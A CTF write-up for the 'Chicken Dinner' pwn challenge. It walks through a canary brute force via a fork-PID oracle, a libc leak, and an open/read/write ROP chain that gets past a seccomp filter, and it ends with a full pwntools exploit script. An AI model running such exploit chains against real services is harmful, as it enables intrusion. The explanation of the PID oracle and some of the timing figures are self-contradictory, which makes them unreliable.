# Chicken Dinner · Pwn · 300 pts

> **Archive Writeup** — detailed educational record (Markdown only; no `.tex`/`.pdf`, ADR-0003).
> Audience: future-operator / teammates / portfolio. Long enough that a teammate could reproduce the solve.

**Flag:** `boroCTF{H0LY_Y0U_@R3_TH3_G04T}`

---

## Challenge

> I'm hosting a HUGE dinner party and everyone's invited! Though one condition ... I'm severely allergic to shellfish so no shells at the table. You better be good at using your utensils!
>
> Flag Format: `boroCTF{Looks_Good_Tastes_Bad}`

Connection: `nc gbdnqumsoif3.boroctf.com 11942`

---

## Recon

Handout: `dinner.zip` containing (at minimum) the `dinner_party` binary and `libc.so.6` (glibc 2.35).

Binary properties (from checksec / manual inspection):

| Property | Value |
|---|---|
| Architecture | x86-64 ELF |
| PIE | **Disabled** (fixed load address) |
| Stack Canary | **Enabled** |
| NX | Enabled |
| RELRO | Partial |

The binary implements a dinner-party menu: options include `set_table` (1) and `make_speech` (2). Key observations from a disassembly:

- `set_table()`: calls `getpid()`, prints the PID as "My assigned seat is: N", then **`fork()`s**. The child returns to the menu loop; the parent blocks in `wait()`.
- `make_speech()`: calls `read(0, buf, 0x400)` into a **136-byte** (`0x88`) stack buffer — a classic stack buffer overflow. A stack canary sits at `rbp - 0x08`, so `buf → canary` distance is `0x88` bytes.
- A **seccomp filter** is installed per `make_speech` call: policy is `default ALLOW` with explicit `KILL` rules for `execve(59)` and `execveat(322)`. This is the "no shells" constraint — shellcode or a `system("/bin/sh")` chain will be killed by the kernel. The intended path is **open / read / write** (ORW).
- **No PIE** means gadget addresses in the binary are fixed. Crucially, the `menu()` function encodes literal 64-bit constants via `movabs` immediates, and unaligned reads of those instruction bytes expose three useful gadgets:
  - `0x401566`: `xchg rdi, rax ; ret`
  - `0x401569`: `pop rcx ; xor rax, rax ; ret`
  - `0x401573`: `add rax, rcx ; ret`
  - `0x40101a`: `ret` (stack alignment)

  There is **no `pop rsi`, `pop rdx`, or `syscall`** anywhere in the binary — `rsi` and `rdx` must come from libc after a leak.

---

## Vulnerability / Key Insight

### 1. Stack Buffer Overflow (BOF) + Canary

`make_speech()` reads `0x400 = 1024` bytes into a `0x88 = 136`-byte buffer — a straightforward stack BOF. The canary at `buf + 0x88` must be preserved or leaked; corrupting it triggers `__stack_chk_fail`, which the binary's `signal(6)` handler catches to write `logs.txt` then calls `exit(1)` (the serving child dies).

### 2. Canary Re-randomisation Per TCP Connection

This is the central constraint. The canary is produced during `main()` startup and is **fixed for the lifetime of that process**. However the server calls `set_table() → fork()` for each serving session — children inherit the parent's canary. A new TCP connection to a *fresh* server process would get a new canary, but within one TCP connection all menu interactions share the same canary.

The canary cannot be printed directly (no format-string bug, no leak gadget). It must be brute-forced — but a 7-byte brute at 256 values each ($256^7 \approx 72 \times 10^{15}$) is infeasible without structure.

### 3. Fork-Survival PID Oracle

The key insight: the serving child produced by `set_table → fork()` has a **PID**, printed before the fork. If the canary guess is **wrong**, `__stack_chk_fail` kills that child (PID disappears). The parent's `wait()` resumes and the next `set_table` call produces a **new child with a lower PID** (Linux kernel PID assignment wraps; a freshly-died child's slot may be reused immediately, but more practically: the surviving parent's next child gets a PID **below** the previous one because the count resets toward a lower floor — or more precisely, the floor from which PIDs climb is lower when a child died). A **correct** partial canary byte allows the child to survive, and the next `set_table` call returns a PID **above** the current floor.

This gives a **byte-by-byte oracle**:

1. Establish a **floor** PID by calling `set_table` twice and recording the higher value.
2. For each canary byte position (1 through 7; byte 0 is always `0x00`):
   - Send `make_speech` with `'A' * 0x88 + known_prefix + guess_byte`.
   - Then immediately call `set_table` and read its PID.
   - If the new PID $>$ floor: the guess byte was correct (child survived) → record it, update floor.
   - If PID $\leq$ floor: wrong byte, child died → try next value.

Total worst-case guesses: $7 \times 256 = 1792$ (average $\approx 896$). At ~0.5 s remote RTT that is ~450 s, which fits within the **~600 s wall-clock jail timer** the server enforces per connection.

### 4. Seccomp ORW Constraint

Because `execve`/`execveat` are blocked at the kernel level (seccomp `KILL`), a `one_gadget` or `system()` chain will crash the process instead of launching a shell. The flag must be read with:

```
open(path, O_RDONLY)  ->  rax = fd
read(fd, buf, n)
write(1, buf, n)
```

The `xchg rdi, rax ; ret` binary gadget is the linchpin: after `open()` returns the file descriptor in `rax`, this gadget moves it into `rdi` for the subsequent `read()` call — eliminating the need to know the fd value in advance.

---

## Exploitation

### Phase 0 — RTT / Timing Tuning

Each oracle round-trip must be fast. The naive approach (two separate sends: menu option + speech payload) creates two packets that may be coalesced by the kernel's TCP stack, causing the server's `read()` in `make_speech` to slurp the following `1\n` (the `set_table` trigger) into the speech payload. This causes a recv desync.

Fix: send `b"2\n" + payload` in one write, then `sleep(0.06)` (60 ms), then send `b"1\n"`. The 60 ms gap is long enough for `make_speech`'s `read()` to consume the combined first packet before the second packet arrives, but short enough that we stay within the jail budget. A `resync()` function (drain + send `b"9\n"` for an invalid menu choice → re-anchor on `> `) handles rare remaining slurps non-fatally.

### Phase 1 — Canary Brute via Fork-PID Oracle

```
known = b"\x00"
for pos in 1..7:
    for guess in 0..255:
        send "2\n" + "A"*0x88 + known + bytes([guess])
        sleep(60ms)
        send "1\n"
        pid = read_seat()
        if pid > floor:
            known += bytes([guess])
            floor = pid
            break
canary = u64(known)
```

After ~400 s (worst case) the full 8-byte canary is known.

### Phase 2 — Libc Leak via puts(puts@got) + ret2main

With the canary in hand, build a ROP chain for `make_speech`:

```
padding (0x88) | canary | saved_rbp (0) | ROP chain
```

The ROP chain uses `set_rdi(puts_got)` (synthesised via `pop rcx; xor rax, rax ; ret → add rax, rcx ; ret → xchg rdi, rax ; ret`) then a `ret` for stack alignment, then `puts@plt`, then `main` to loop back.

`puts` prints `puts@libc_real_address\n`. Parse the 6 bytes, compute `libc_base = puts_libc - libc.symbols["puts"]`. Verify alignment: `libc_base & 0xfff == 0`.

Now we have `pop rdi`, `pop rsi`, `pop rdx;rbx` gadgets from libc:

```
pop_rdi     = libc_base + 0x2a3e5
pop_rsi     = libc_base + 0x2be51
pop_rdx_rbx = libc_base + 0x904a9
```

### Phase 3 — ORW ROP Chain

Build the stage-2 chain (still in the same TCP connection, over `make_speech` again):

```
ret          # stack alignment
read(0, bss, 64)          # receive path string from stdin
open(bss, 0)              # fd -> rax
xchg rdi, rax             # move fd to rdi (binary gadget 0x401566)
read(fd, bss+0x200, 256)  # read flag content
write(1, bss+0x200, 256)  # print it
main                       # loop
```

After sending the ROP chain, send the flag path: `b"/app/flag.txt\x00".ljust(64, b"\x00")` via stdin (the `read(0, bss, 64)` consumes it). The binary writes the flag bytes to stdout.

### Timing / Jail Caveat

The server enforces a **~600 s wall-clock jail** per connection (measured: a clean speech dies at $t = 601$ s). The canary brute takes roughly 400–460 s. The entire exploit (brute + stage1 + stage2) must complete within one connection. With the 60 ms inter-packet gap the numbers work out.

### Local Rosetta Caveat

When running the binary under Docker + Rosetta (Apple Silicon host, `linux/amd64` emulation), the dynamic linker may map `libc.so.6` at a **low address** (e.g. `0x00007f...` truncated to 3 bytes). `puts` would then print only 3 bytes and the leak would appear misaligned. This is a Rosetta artifact — the real remote libc sits at `0x7f...` so the leak is a full 6 bytes. Do not trust local Rosetta for libc-gadget validation; verify gadget offsets against the handout `libc.so.6` with `ROPgadget` or `ropper`.

### Final Solve Script

```python
#!/usr/bin/env python3
# Chicken Dinner - BoroCTF pwn (300)
#
# Bug: make_speech() -> read(0, buf[rbp-0x90], 0x400): stack BOF, canary-guarded
#   (offset buf->canary = 0x88).
# Seccomp (per make_speech): default ALLOW, KILLs only execve/execveat -> ORW.
# No PIE. menu() bakes rdi/rax helper gadgets into movabs immediates:
#   0x401566 xchg rdi,rax;ret  0x401569 pop rcx;xor rax,rax;ret  0x401573 add rax,rcx;ret
#   0x40101a ret
# Canary re-randomises PER TCP CONNECTION; set_table() prints getpid() then fork()s,
# the CHILD returns to the menu loop and keeps serving (forks share the parent canary).
# Leak the canary byte-by-byte in ONE connection via a fork-survival PID oracle:
#   wrong canary -> __stack_chk_fail -> signal(6) handler writes logs.txt + exit(1):
#   the serving child dies, its parent's wait() resumes serving at a LOWER pid (floor);
#   correct partial canary -> child survives -> next set_table pid > floor.
# Stage1 leaks libc (puts(puts@got)+ret2main); Stage2 ORW /app/flag.txt.
#
# JAIL: ~600s wall-clock per connection (measured) -> the brute MUST fit. Each guess is
# made a single ~0.5s round-trip: send "2\n"+payload, sleep 80ms (so make_speech's read
# consumes the payload before the separate "1\n" packet arrives, avoiding slurp), then
# send "1\n" and read the seat pid.  ~896 guess worst-case ~ 460s, fits the budget.
import sys, re, os, time
from pwn import *

context.arch = "amd64"
context.log_level = "info"

HERE = os.path.dirname(os.path.abspath(__file__))
elf  = ELF(os.path.join(HERE, "dinner_party"), checksec=False)
libc = ELF(os.path.join(HERE, "libc.so.6"), checksec=False)

HOST, PORT = "gbdnqumsoif3.boroctf.com", 11942
BUF = 0x88
SLEEP = 0.06   # gap so make_speech read() consumes payload before "1\n" arrives (tuned)

pop_rcx_xor = 0x401569
add_rax_rcx = 0x401573
xchg_rdi    = 0x401566
ret_g       = 0x40101a
puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main     = elf.symbols["main"]

OFF_POP_RDI     = 0x2a3e5
OFF_POP_RSI     = 0x2be51
OFF_POP_RDX_RBX = 0x904a9

MODE = sys.argv[1] if len(sys.argv) > 1 else "remote"

def set_rdi(v):
    return p64(pop_rcx_xor) + p64(v) + p64(add_rax_rcx) + p64(xchg_rdi)

def conn():
    if MODE == "remote":
        return remote(HOST, PORT, timeout=20)
    return remote("127.0.0.1", 9999, timeout=20)

PROMPT = b"> "

def read_seat(p):
    """consume one 'My assigned seat is: N\\n\\n' + menu, return N (resync-tolerant)."""
    p.recvuntil(b"seat is: ", timeout=12)
    num = p.recvuntil(b"\n", timeout=12)
    p.recvuntil(PROMPT, timeout=12)
    return int(num.strip())

def set_table(p):
    p.send(b"1\n")
    return read_seat(p)

def guess_cycle(p, prefix):
    """one fast oracle round-trip: speech(payload) then set_table; return pid.
    On a rare TCP-coalesce slurp the seat parse fails -> raise to trigger resync."""
    p.send(b"2\n" + b"A" * BUF + prefix)
    time.sleep(SLEEP)
    p.send(b"1\n")
    return read_seat(p)

def resync(p):
    """drain whatever is buffered back to a clean menu prompt."""
    try:
        p.clean(0.3)
    except Exception:
        pass
    # ask for the menu via an invalid choice that just reprints, then anchor on prompt
    p.send(b"9\n")
    p.recvuntil(PROMPT, timeout=12)

def leak_canary(p):
    known = b"\x00"
    p.recvuntil(PROMPT, timeout=12)
    set_table(p)
    floor = set_table(p)
    t0 = time.time()
    for pos in range(1, 8):
        guess = 0
        while guess < 256:
            try:
                cur = guess_cycle(p, known + bytes([guess]))
            except (ValueError, EOFError) as e:
                if isinstance(e, EOFError):
                    log.failure("connection died at byte %d guess %#x (+%.0fs)",
                                pos, guess, time.time() - t0)
                    return None
                # TCP-coalesce slurp -> resync and RETRY the same guess
                resync(p)
                floor = set_table(p)       # re-establish floor cleanly
                continue
            if cur > floor:                # serving child survived -> byte correct
                known += bytes([guess])
                log.info("canary[%d]=0x%02x pid=%d  %s  (+%.0fs)",
                         pos, guess, cur, known.hex(), time.time() - t0)
                floor = cur
                break
            floor = cur
            guess += 1
        else:
            log.failure("byte %d not found", pos)
            return None
    canary = u64(known)
    log.success("CANARY = %#018x  (brute %.0fs)", canary, time.time() - t0)
    open(os.path.join(HERE, "canary.txt"), "w").write(hex(canary))
    return canary

def exploit():
    p = conn()
    canary = leak_canary(p)
    if canary is None:
        return None

    # ---- stage 1: leak libc via puts(puts@got) then ret2main ----
    rop1 = set_rdi(puts_got) + p64(ret_g) + p64(puts_plt) + p64(main)
    p.send(b"2\n")
    p.recvuntil(b"make a speech!\n", timeout=12)
    p.send(b"A" * BUF + p64(canary) + p64(0) + rop1)
    line = p.recvuntil(b"\n", timeout=12)
    leak = line[:-1]
    log.info("leak bytes (%d): %r", len(leak), leak)
    puts_libc = u64(leak.ljust(8, b"\x00")[:8])
    libc.address = puts_libc - libc.symbols["puts"]
    log.info("puts=%#x libc_base=%#x", puts_libc, libc.address)
    if (libc.address & 0xfff) != 0:
        log.failure("leak misaligned base=%#x (%d bytes)", libc.address, len(leak))
        return None
    p.recvuntil(PROMPT, timeout=12)

    pop_rdi     = libc.address + OFF_POP_RDI
    pop_rsi     = libc.address + OFF_POP_RSI
    pop_rdx_rbx = libc.address + OFF_POP_RDX_RBX
    read_f  = libc.symbols["read"]
    open_f  = libc.symbols["open"]
    write_f = libc.symbols["write"]
    bss = elf.bss(0x500)

    def orw():
        # read(0, bss, 64)  <- path string from stdin
        r  = p64(ret_g)
        r += p64(pop_rdi)+p64(0)+p64(pop_rsi)+p64(bss)+p64(pop_rdx_rbx)+p64(64)+p64(0)+p64(read_f)
        # open(bss, 0)  -> fd in rax
        r += p64(pop_rdi)+p64(bss)+p64(pop_rsi)+p64(0)+p64(pop_rdx_rbx)+p64(0)+p64(0)+p64(open_f)
        # rdi <- rax (the REAL fd, no fd==3 assumption) via binary xchg rdi,rax
        r += p64(xchg_rdi)
        # read(fd, bss+0x200, 256)  -- rdi already = fd
        r += p64(pop_rsi)+p64(bss+0x200)+p64(pop_rdx_rbx)+p64(256)+p64(0)+p64(read_f)
        # write(1, bss+0x200, 256)
        r += p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(bss+0x200)+p64(pop_rdx_rbx)+p64(256)+p64(0)+p64(write_f)
        r += p64(main)
        return r

    # try several candidate flag paths (cheap: each is one speech, same connection)
    candidates = [b"/app/flag.txt", b"flag.txt", b"./flag.txt", b"/flag.txt",
                  b"/flag", b"/srv/app/flag.txt", b"app/flag.txt", b"../flag.txt",
                  b"/home/flag.txt", b"/app/flag", b"flag"]
    for path in candidates:
        p.send(b"2\n"); p.recvuntil(b"make a speech!\n", timeout=12)
        p.send(b"A" * BUF + p64(canary) + p64(0) + orw())
        time.sleep(0.3)
        p.send((path + b"\x00").ljust(64, b"\x00"))
        out = p.recvrepeat(2.0)
        printable = bytes(c for c in out if 32 <= c < 127)
        log.info("path %-18r -> %r", path, printable[:60])
        m = re.search(rb"(boroCTF|grey|flag)\{[^}]*\}", out)
        if m:
            flag = m.group().decode()
            log.success("FLAG: %s", flag)
            open(os.path.join(HERE, "flag_out.txt"), "w").write(flag + "\n")
            return flag
        # resync to a clean prompt before next path
        try:
            p.clean(0.2); p.send(b"9\n"); p.recvuntil(PROMPT, timeout=12)
        except Exception:
            break
    log.failure("no flag from any candidate path")
    return None

if __name__ == "__main__":
    f = exploit()
    print("RESULT:", f)
```

---

## Flag & Lesson

`boroCTF{H0LY_Y0U_@R3_TH3_G04T}`

**Why it worked:** The fork-server model that is common in CTF network daemons inadvertently provides a byte-at-a-time canary oracle: child processes inherit the parent's canary, so the canary is constant across all fork children within one TCP connection, and the child's survival (observable via the printed PID climbing vs. falling) leaks one byte per guess. Combined with seccomp's execution of an ORW chain (never assume `execve` is available when a server description says "no shells") and the `xchg rdi, rax` gadget to forward `open()`'s return value directly into `read()` without knowing the fd in advance, the exploit avoids all guesswork about file descriptor numbering. The critical engineering lesson is timing: a ~600 s jail timer and ~0.5 s remote RTT means the brute budget is tight, and a single extra round-trip per guess (two separate sends instead of one coalesced write) can blow the budget. Measure and tune `sleep` delays; build a `resync()` escape hatch for TCP-coalesce slurps rather than letting one corrupted recv abort the whole run.
